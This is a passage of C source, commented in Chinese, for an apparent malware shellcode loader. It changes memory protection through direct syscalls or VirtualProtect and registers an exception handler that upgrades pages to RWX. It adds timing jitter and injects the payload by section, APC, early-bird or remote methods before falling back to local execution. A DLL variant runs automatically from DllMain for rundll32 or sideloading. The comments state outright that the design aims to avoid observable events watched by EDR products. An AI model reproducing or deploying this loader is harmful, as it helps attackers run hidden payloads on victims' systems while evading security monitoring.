    const char *prot_name = "RX";
#endif
    DWORD old = 0;
    BOOL flipped = FALSE;
    pVirtualProtect vp = (pVirtualProtect)R(k32, "VirtualProtect");
#ifdef _WIN64
    if (via_syscall && g_prot_stub) {
        fnNtProt np = (fnNtProt)g_prot_stub;
        PVOID  ba = work;
        SIZE_T sz = alloc;
        NTSTATUS_T st = np((HANDLE)-1, &ba, &sz, target_prot, &old);
        if (st == 0) flipped = TRUE; else logf_("[6] syscall protect st=0x%08lX", (unsigned long)st);
    }
#endif
    if (!flipped) {
        if (!vp) fatal("protect api resolve failed");
        if (!vp(work, alloc, target_prot, &old))
            logf_("[6] protect failed %lu", (unsigned long)GetLastError());
    }
    logf_("[6] RW -> %s @ %p (%s)", prot_name, work, flipped ? "syscall" : "kernel32");

#if defined(PROT_AUTO)
    /* auto: 先按 RX 跑; 载荷若自写内存, VEH 就地升级 RWX。
     *
     * 旧实现在这里又调了一次 vp(work, alloc, PAGE_EXECUTE_READ) —— 但第 6 步
     * 在 PROT_AUTO 下 target_prot 已经是 PAGE_EXECUTE_READ(PROT_RWX 与
     * PROT_AUTO 互斥, 只会定义一个), 所以那次调用是纯粹的重复, 白送一个
     * 可观测的 VirtualProtect 事件。已移除。
     *
     * 另外提醒: RX -> 写违规 -> VEH 升 RWX 这条信号链本身是主流 EDR 的
     * 重点监控项, auto 模式只应在确认载荷确实自解密时使用。 */
    g_pbase = work;
    g_psize = alloc;
    g_vp = vp;
    {
        typedef void *(WINAPI *pAVH)(ULONG, void *);
        pAVH avh = (pAVH)R(k32, "AddVectoredExceptionHandler");
        if (avh) { avh(1, (void *)veh_probe); logf_("[6] 已注册 VEH (写违规自动升 RWX)"); }
    }
#endif

    /* --- 7. 抖动 [V3-3] ---
     * guard/anti 已前移到第 0 步（下载/解密之前），此处不再重复调用，
     * 避免重复的 Sleep 延迟与重复评分。仅保留执行前抖动打断时序关联。 */
    {
        pSleep slp = (pSleep)R(k32, "Sleep");
#ifndef JITTER_BASE
#define JITTER_BASE 300
#endif
#ifndef JITTER_SPAN
#define JITTER_SPAN 700
#endif
        DWORD j = (DWORD)JITTER_BASE + (GetTickCount() % (DWORD)JITTER_SPAN);
        logf_("[7] jitter sleep %lu ms", (unsigned long)j);
        if (slp) slp(j);
    }

    /* --- 8. 执行 --- */
    verify_trace("ready");
    if (verify_only()) {
        logf_("[V] verify-only: marker written, payload not executed");
        return 0;
    }

#if defined(INJECT_SECTION) && defined(_WIN64)
    if (inject_section(k32, work, dlen)) {
        logf_("[I] section-injected, skip local execution");
        return 0;
    }
    logf_("[I] section injection failed -> fallback to local");
#elif defined(INJECT_REMOTE) || defined(INJECT_APC) || defined(INJECT_EARLYBIRD)
    if (inject_payload(k32, work, dlen)) {
        logf_("[I] injected, skip local execution");
        return 0;
    }
    logf_("[I] injection failed -> fallback to local");
#endif

    logf_("[8] executing (%s) @ %p ...", mode, work);
    exec_payload(k32, work, mode);
    logf_("[9] payload returned");
    return 0;
}

/* ===================================================================== *
 *  入口: GUI_MODE 无控制台(无黑框), 否则控制台版                        *
 * ===================================================================== */
#ifdef GUI_MODE
int WINAPI WinMain(HINSTANCE hInst, HINSTANCE hPrev, LPSTR lpCmd, int nShow)
{
    (void)hInst; (void)hPrev; (void)lpCmd; (void)nShow;
    return loader_main(__argc, __argv);
}
#else
int main(int argc, char **argv)
{
    return loader_main(argc, argv);
}
#endif

/* ===================================================================== *
 *  DLL 形态 (v1.4)                                                      *
 *  导出 Run()/Load() 供 rundll32 / 侧载调用；DllMain 默认在独立线程     *
 *  自动执行，设 LDR_DLL_MANUAL=1 可改成只由导出函数触发。               *
 * ===================================================================== */
#if defined(LOADER_DLL)
extern "C" __declspec(dllexport) void Run(void)
{
    loader_main(0, NULL);
}
extern "C" __declspec(dllexport) void Load(void)
{
    loader_main(0, NULL);
}
static DWORD WINAPI dll_autorun(LPVOID)
{
    loader_main(0, NULL);
    return 0;
}
BOOL WINAPI DllMain(HINSTANCE hInst, DWORD reason, LPVOID reserved)
{
    (void)hInst; (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        char v[8] = {0};
        if (!(GetEnvironmentVariableA("LDR_DLL_MANUAL", v, sizeof(v)) && v[0] == '1')) {
            CreateThread(NULL, 0, dll_autorun, NULL, 0, NULL);
        }
    }
    return TRUE;
}
#endif
